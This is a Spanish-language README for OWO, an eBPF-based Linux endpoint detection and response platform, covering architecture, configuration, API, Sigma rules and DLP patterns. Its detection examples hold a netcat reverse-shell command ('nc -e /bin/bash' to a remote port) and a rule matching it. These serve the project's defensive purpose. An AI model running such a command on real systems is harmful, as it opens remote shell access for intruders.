

# OWO — Plataforma EDR para Linux

![OWO](assets/owo.png)

OWO es una plataforma de Detección y Respuesta en Endpoints (EDR) para Linux desarrollada con Go y eBPF. Proporciona visibilidad a nivel de kernel sobre la actividad de procesos, archivos, red y privilegios en los endpoints Linux, con un backend centralizado para detección, alertas y respuesta a incidentes.

---

## Características

- **Monitoreo en Kernel con eBPF** — se conecta a execve, archivos (openat/unlink/rename), red (connect/sendto), escalada de privilegios, finalización de procesos, carga de módulos del kernel y eventos de escritura
- **Detección con Reglas Sigma** — evaluación en flujo continuo de reglas compatibles con Sigma contra eventos normalizados
- **Árbol de Procesos** — árbol de procesos en tiempo real e histórico por host, visualizado en la interfaz web
- **Antivirus (ClamAV)** — escaneo AV bajo demanda y en tiempo real con soporte de instalación automática
- **Escaneo DLP** — detecta datos sensibles (tarjetas de crédito, SSNs, claves AWS, claves privadas, contraseñas, tokens bearer) en archivos
- **Control de Dispositivos** — monitoreo de USB/escritura mediante eventos de escritura de eBPF
- **Respuesta a Incidentes (IR)** — aislar host, matar proceso, recopilar artefactos de triage, liberar del aislamiento
- **Enriquecimiento GTFOBins** — etiqueta eventos con binarios conocidos LOL (Living-off-the-Land)
- **Etiquetado MITRE ATT&CK** — mapea eventos y alertas a técnicas ATT&CK
- **Multi-inquilino** — `tenant_id` con alcance en todos los eventos, alertas y reglas
- **Panel Web** — Interfaz Next.js con flujo de alertas en tiempo real, inventario de hosts, gestión de reglas y visualización del árbol de procesos
- **NATS JetStream** — pipeline de eventos desacoplado con soporte de reproducción

---

## Arquitectura

```
  [AGENTS / eBPF]
       |  execve, file, network, privilege, exit, module
       |  NATS / gRPC (mTLS)
       v
  [INGEST] --> [NORMALIZE] --> [DETECTION] --> [ALERTS]
       |              |               |              |
       v              v               v              v
  [ClickHouse]   [PostgreSQL]    [NATS JetStream]  [IR DISPATCHER]
                                                        |
                                                        v
                                                  [AGENT: IR commands]

  [WEB UI (Next.js)] <--> [API Gateway] <--> PostgreSQL / NATS
```

Consulte [docs/ARCHITECTURE.md](docs/ARCHITECTURE.md) para el documento de diseño completo, incluido el esquema, la especificación de la API, la puntuación de riesgo y el motor del árbol de procesos.

---

## Estructura del Proyecto

```
OWO/
├── bpf/                  # eBPF C programs (execve, file, network, privilege, exit, write, module, process)
├── cmd/
│   ├── edr-client/       # Main agent binary
│   ├── api/              # REST API gateway
│   ├── ingest/           # Event ingestion service
│   ├── normalize/        # Event normalization service
│   ├── detection/        # Sigma detection engine
│   └── ir-dispatcher/    # Incident response command dispatcher
├── pkg/
│   ├── monitor/          # eBPF loaders (execve, file, network, privilege, exit, write, module, process)
│   ├── events/           # ECS-like event schema
│   ├── detection/        # Rule evaluation engine
│   ├── sigma/            # Sigma YAML parser and compiler
│   ├── behavior/         # Behavioral correlation (e.g. reverse shell detection)
│   ├── dlp/              # Data Loss Prevention scanner
│   ├── clamav/           # ClamAV integration
│   ├── devicecontrol/    # Device control (USB/write)
│   ├── gtfobins/         # GTFOBins enrichment
│   ├── enrich/           # Exec enrichment (SHA256, inode, container ID)
│   ├── proc/             # /proc utilities
│   ├── ir/               # IR command types
│   ├── edr/              # Agent transport (NATS, remote)
│   ├── store/            # PostgreSQL store
│   ├── config/           # Config loader
│   └── logger/           # Structured logger
├── frontend/             # Next.js web dashboard
├── deploy/               # Docker Compose, Dockerfiles, Nginx, DB init schemas
├── sigma/rules/          # Sigma YAML detection rules
├── contrib/
│   ├── gtfobins.json     # GTFOBins data
│   ├── owo.service       # systemd unit
│   └── owo.logrotate     # logrotate config
├── config.yaml           # Agent config (dev)
├── config.production.yaml# Agent config (production)
└── Makefile              # Build eBPF objects + agent binary
```

---

## Requisitos

### Agente (host Linux)
- Kernel Linux >= 5.x con BTF habilitado
- Privilegios de root (requeridos para eBPF/kprobe)
- Go 1.23+
- `clang`, `llvm`, `linux-headers-$(uname -r)` (para compilar eBPF)

```bash
# Debian/Kali
apt install clang llvm linux-headers-$(uname -r) golang-go
```

### Backend e Interfaz
- Docker y Docker Compose

---

## Compilación

```bash
# Build eBPF objects and agent binary
make

# Build only eBPF
make bpf

# Build only Go binary
make go

# Update GTFOBins data
make fetch-gtfobins

# Clean build artifacts
make clean
```

Binario de salida: `bin/edr-client`

---

## Configuración

Edite `config.yaml` (desarrollo) o `config.production.yaml` (producción):

```yaml
agent:
  name: ""        # agent name (auto-detected if empty)
  hostname: ""    # override hostname
  group: ""       # agent group label

output:
  file:
    enabled: true
    path: "/var/log/edr/events.jsonl"
  stderr: false   # print events to console (dev only)
  nats:
    enabled: true
    url: "nats://127.0.0.1:4222"
    subject: "events.default"
    tenant_id: "default"

monitor:
  execve: true
  file_events: true
  network_events: true
  privilege_events: true
  exit_events: true
  module_events: true
  write_events: false          # set true for Device Control (USB copy monitoring)
  process_events: false
  file_watch_all_paths: false
  sigma_rules_path: "sigma/rules"
  clamav_scan_paths: ["/tmp", "/var/tmp", "/home"]
  realtime_av_scan: false      # scan each executed binary in real-time
  dlp_scan_paths: ["/tmp", "/var/tmp", "/home"]
  gtfobins_path: "contrib/gtfobins.json"

logging:
  level: warn
```

---

## Instalación del Agente

Para instrucciones de instalación completas (instalador en una línea, instalación de paquetes, referencia de configuración, gestión de servicios, resolución de problemas) consulte:

**[docs/AGENT-INSTALL.md](docs/AGENT-INSTALL.md)**

### Inicio rápido (una línea)

```bash
curl -fsSL https://github.com/adriyansyah-mf/OWO/releases/latest/download/install.sh | sudo NATS_URL=nats://192.168.1.3:4222 sh
```

> Reemplace `192.168.1.3` por la IP de su servidor backend.

### Ejecutar desde el código fuente

```bash
# Run with default config
sudo ./bin/edr-client

# Run with custom config
sudo ./bin/edr-client -config config.production.yaml
```

---

## Desplegar Stack Backend

```bash
cd deploy

# Start full stack (NATS, PostgreSQL, Redis, backend services, frontend, Nginx)
docker compose up -d

# Start only infrastructure (NATS, Postgres, Redis)
docker compose -f docker-compose.infra.yml up -d
```

Servicios:
| Servicio | Puerto | Descripción |
|---------|------|-------------|
| Nginx (proxy) | 80 | Proxy inverso para Interfaz Web + API |
| API Gateway | 8080 | API REST (`/api/v1/...`) |
| NATS | 4222 / 8222 | Bus de mensajes / monitoreo |
| PostgreSQL | 5432 | Metadatos (hosts, reglas, alertas, registro IR) |
| Redis | 6379 | Caché de reglas para recarga en caliente |
| Frontend (Next.js) | — | Panel web (servido a través de Nginx) |

---

## Referencia de la API

```
# Hosts
GET    /api/v1/hosts                    # List hosts
GET    /api/v1/hosts/{id}               # Host detail + risk score
GET    /api/v1/hosts/{id}/process-tree  # Process tree

# Alerts
GET    /api/v1/alerts                   # List alerts
GET    /api/v1/alerts/{id}              # Alert detail
POST   /api/v1/alerts/{id}/acknowledge  # Acknowledge alert

# Rules
GET    /api/v1/rules                    # List rules
POST   /api/v1/rules                    # Upload Sigma rule (YAML)
PUT    /api/v1/rules/{id}               # Update rule
DELETE /api/v1/rules/{id}               # Delete rule
POST   /api/v1/rules/{id}/enable        # Enable rule
POST   /api/v1/rules/{id}/disable       # Disable rule

# Incident Response
POST   /api/v1/ir/isolate               # Isolate host (body: { "host_id": "..." })
POST   /api/v1/ir/release               # Release host from isolation
POST   /api/v1/hosts/{id}/kill-process  # Kill process (body: { "pid": 12345 })
POST   /api/v1/hosts/{id}/collect       # Collect triage artifacts
GET    /api/v1/ir/actions               # IR action audit log

# AV / DLP
POST   /api/v1/av/scan                  # Trigger AV scan
GET    /api/v1/dlp/results              # DLP scan results
GET    /api/v1/dlp/patterns             # List DLP patterns
POST   /api/v1/dlp/patterns             # Add DLP pattern

# Health
GET    /api/v1/health
```

---

## Reglas de Detección (Sigma)

Coloque reglas YAML compatibles con Sigma en `sigma/rules/`. Las reglas se evalúan en modo de flujo continuo contra eventos normalizados.

Ejemplo de estructura de regla:
```yaml
title: Suspicious Netcat Reverse Shell
id: proc-lnx-netcat-revshell
status: test
logsource:
  category: process_creation
  product: linux
detection:
  selection:
    CommandLine|contains: ' -e '
    Image|endswith:
      - '/nc'
      - 'ncat'
  condition: selection
level: high
tags:
  - attack.execution
  - attack.t1059
```

---

## Esquema de Eventos

Los eventos se normalizan a un esquema similar a ECS:

```json
{
  "@timestamp": "2026-02-15T12:34:56.789Z",
  "tenant_id": "default",
  "host_id": "host-abc123",
  "event_type": "process_start",
  "process": {
    "pid": 1234,
    "ppid": 1000,
    "executable": "/usr/bin/nc",
    "command_line": "nc -e /bin/bash 10.0.0.1 4444",
    "name": "nc",
    "hash": { "sha256": "..." }
  },
  "user": { "id": "1000", "name": "user" },
  "host": { "hostname": "server01" },
  "threat": {
    "mitre": ["T1059"],
    "gtfobins": ["shell"]
  }
}
```

---

## Patrones DLP

Patrones integrados (configurables mediante API):

| ID | Patrón | Severidad |
|----|---------|----------|
| `cc` | Números de tarjeta de crédito | Alta |
| `ssn` | Números de Seguro Social | Alta |
| `aws_key` | Claves de Acceso AWS (`AKIA...`) | Crítica |
| `aws_secret` | Claves Secretas AWS | Crítica |
| `api_key` | Claves API genéricas | Alta |
| `private_key` | Claves privadas PEM | Crítica |
| `password` | Contraseñas en archivos de configuración | Media |
| `bearer` | Tokens Bearer | Alta |

---

## Puntuación de Riesgo

Las puntuaciones de riesgo de los hosts se calculan como:

```
score = base_score × mitre_mult × recency_decay

base_score  = Σ (severity_weight × count) / max_alerts
  critical=10, high=5, medium=2, low=1

mitre_mult  = 1 + (0.1 × unique_MITRE_techniques_last_24h)
recency     = 1.0 (<1h) | 0.8 (<24h) | 0.5 (older)
```

---

## Notas de Seguridad

- El agente se ejecuta como **root** — restrinja el binario y la configuración a acceso solo de root.
- Utilice la unidad systemd proporcionada con opciones de endurecimiento (`contrib/owo.service`).
- No almacene credenciales en `config.yaml` en texto claro si el archivo es legible por todos; utilice variables de entorno para valores sensibles.
- Consulte [SECURITY.md](SECURITY.md) para la política de divulgación de vulnerabilidades.

---

## Registro de Cambios

Consulte [CHANGELOG.md](CHANGELOG.md).

---

## Licencia

Copyright (c) 2026 OWO Contributors

Este proyecto está licenciado bajo la **GNU General Public License v2.0 o posterior (GPL-2.0-or-later)**.

Usted es libre de redistribuir y/o modificar este software bajo los términos de la Licencia Pública General GNU publicada por la Free Software Foundation; ya sea la versión 2 de la Licencia, o (a su elección) cualquier versión posterior.

Este software se distribuye con la esperanza de que sea útil, pero SIN NINGUNA GARANTÍA; incluso sin la garantía implícita de COMERCIABILIDAD o ADECUACIÓN PARA UN PROPÓSITO PARTICULAR. Consulte el archivo [LICENSE](LICENSE) para el texto completo de la licencia.
